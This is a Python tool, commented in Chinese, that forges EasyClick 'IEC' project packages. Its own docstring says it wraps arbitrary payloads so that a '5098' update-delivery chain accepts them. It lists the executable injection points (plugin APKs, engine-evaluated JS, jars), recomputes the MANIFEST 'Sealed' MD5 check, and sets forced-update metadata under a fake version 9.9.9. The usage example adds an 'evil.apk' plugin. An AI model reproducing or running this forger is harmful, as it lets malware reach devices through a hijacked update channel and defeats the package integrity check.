# -*- coding: utf-8 -*-
"""IEC 包构造器（EasyClick 工程包）

用途：把任意载荷打进 5098 下发链能接受的 IEC 包。
格式：两种模式
  --mode stream  IEC1 流式 ZIP（local header + data descriptor，无中央目录 / 无 EOCD）
                 与 momo.iec 原包同构，Java ZipInputStream 顺序读取
  --mode zip     标准 ZIP（带中央目录），服务端与多数解包器通吃

EasyClick 工程包内可执行面（按加载优先级）：
  uijar/main.clz      界面层编译产物，运行时由引擎加载
  jar/main.jar        逻辑层 jar，包内 class 会被 dex 化加载
  main.clz            顶层编译类
  plugin/*.apk        插件 APK，引擎按 plugin 目录安装/加载
  layout/*.html       UI 布局，可由 WebView 加载（含 JS）
  slib/*              脚本库，JS 直接被引擎 eval
  META-INF/MANIFEST.MF  Sealed 字段是工程 MD5 自校验，非签名，可重算

用法：
  python _iec_forge.py --out payload.iec --mode stream \
      --add plugin/evil.apk:evil.apk \
      --js "// 载荷 JS" \
      --manifest-sealed auto
"""
import argparse, hashlib, io, json, os, struct, sys, time, zipfile

# ---------------- 流式 ZIP (IEC1) 写入 ----------------

def _dos_time(dt=None):
    dt = dt or time.localtime()
    t = (dt.tm_hour << 11) | (dt.tm_min << 5) | (dt.tm_sec // 2)
    d = ((dt.tm_year - 1980) << 9) | (dt.tm_mon << 5) | dt.tm_mday
    return t, d

def stream_zip(entries):
    """entries: [(name, bytes)] -> IEC1 流式字节串
       每个条目：local header(flag=0x08) + data + data descriptor，末尾无 EOCD
    """
    out = bytearray()
    t, d = _dos_time()
    for name, data in entries:
        nb = name.encode('utf-8')
        crc = zipfile.crc32(data) & 0xFFFFFFFF
        # local file header
        out += b'PK\x03\x04'
        out += struct.pack('<H', 20)        # version needed
        out += struct.pack('<H', 0x0008)    # flag: data descriptor
        out += struct.pack('<H', 0)         # method: store（流式下不压缩最稳）
        out += struct.pack('<HH', t, d)
        out += struct.pack('<I', 0)         # crc 占位
        out += struct.pack('<I', 0)         # csize 占位
        out += struct.pack('<I', 0)         # usize 占位
        out += struct.pack('<H', len(nb))
        out += struct.pack('<H', 0)         # extra len
        out += nb
        out += data
        # data descriptor
        out += b'PK\x07\x08'
        out += struct.pack('<I', crc)
        out += struct.pack('<I', len(data))
        out += struct.pack('<I', len(data))
    return bytes(out)

def std_zip(entries):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_STORED) as z:
        for name, data in entries:
            z.writestr(name, data)
    return buf.getvalue()

# ---------------- 载荷装配 ----------------

DEFAULT_JS = r"""// EasyClick 脚本入口 —— 载荷占位
// 引擎加载后立即执行；UI 线程可直接调用 toast/log/click 等原生桥
function main() {
    log("iec loaded");
}
main();
"""

def build_entries(args):
    entries = []
    # 1) 外部文件注入 name:path
    for spec in (args.add or []):
        if ':' not in spec:
            raise SystemExit('--add 需要 name:path 形式，收到 %r' % spec)
        name, path = spec.split(':', 1)
        with open(path, 'rb') as f:
            entries.append((name.lstrip('/'), f.read()))
        print('  + %-28s %8d B  <- %s' % (name, os.path.getsize(path), path))
    # 2) JS 载荷
    if args.js or args.js_file:
        js = open(args.js_file, 'rb').read() if args.js_file else args.js.encode('utf-8')
        entries.append(('slib/README_API.md', b''))  # 占位，保证目录存在
        entries.append(('slib/payload.js', js))
        print('  + %-28s %8d B  (js payload)' % ('slib/payload.js', len(js)))
    # 3) update.json 元信息
    meta = {
        'version': args.version,
        'force': bool(args.force),
        'dialog': True,
        'msg': args.msg,
        'timeout': 300,
        'ts': int(time.time()),
    }
    entries.append(('res/update.json', json.dumps(meta, ensure_ascii=False).encode('utf-8')))
    print('  + %-28s %8d B' % ('res/update.json', len(json.dumps(meta, ensure_ascii=False).encode())))
    # 4) MANIFEST（Sealed 自校验位）
    if args.manifest_sealed == 'auto':
        h = hashlib.md5()
        for n, dd in sorted(entries):
            h.update(n.encode()); h.update(dd)
        sealed = h.hexdigest()
    else:
        sealed = args.manifest_sealed
    mf = 'Manifest-Version: 1.0\r\nExtension-Name: %s\r\nSealed: %s\r\n\r\n' % (
        args.version, sealed)
    entries.insert(0, ('META-INF/MANIFEST.MF', mf.encode()))
    print('  + %-28s %8d B  (Sealed=%s)' % ('META-INF/MANIFEST.MF', len(mf), sealed))
    return entries

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--out', required=True)
    ap.add_argument('--mode', choices=['stream', 'zip'], default='stream')
    ap.add_argument('--add', action='append', default=[], help='包内路径:本地文件')
    ap.add_argument('--js', default=None)
    ap.add_argument('--js-file', default=None)
    ap.add_argument('--version', default='9.9.9')
    ap.add_argument('--msg', default='更新内容')
    ap.add_argument('--force', action='store_true')
    ap.add_argument('--manifest-sealed', default='auto')
    args = ap.parse_args()

    print('装配条目：')
    entries = build_entries(args)
    data = stream_zip(entries) if args.mode == 'stream' else std_zip(entries)
    with open(args.out, 'wb') as f:
        f.write(data)
    print('\n输出: %s  %d B  md5=%s  mode=%s'
          % (args.out, len(data), hashlib.md5(data).hexdigest(), args.mode))
    # 自检：能被标准 zipfile 读出（标准 zip 校验；流式 zip 应报 no EOCD，属预期）
    try:
        z = zipfile.ZipFile(io.BytesIO(data))
        print('自检(zipfile): OK, %d 条目 -> %s' % (len(z.namelist()), z.namelist()))
    except Exception as e:
        print('自检(zipfile): %s  (stream 模式下为预期，Java ZipInputStream 可顺序读)' % e)

if __name__ == '__main__':
    main()
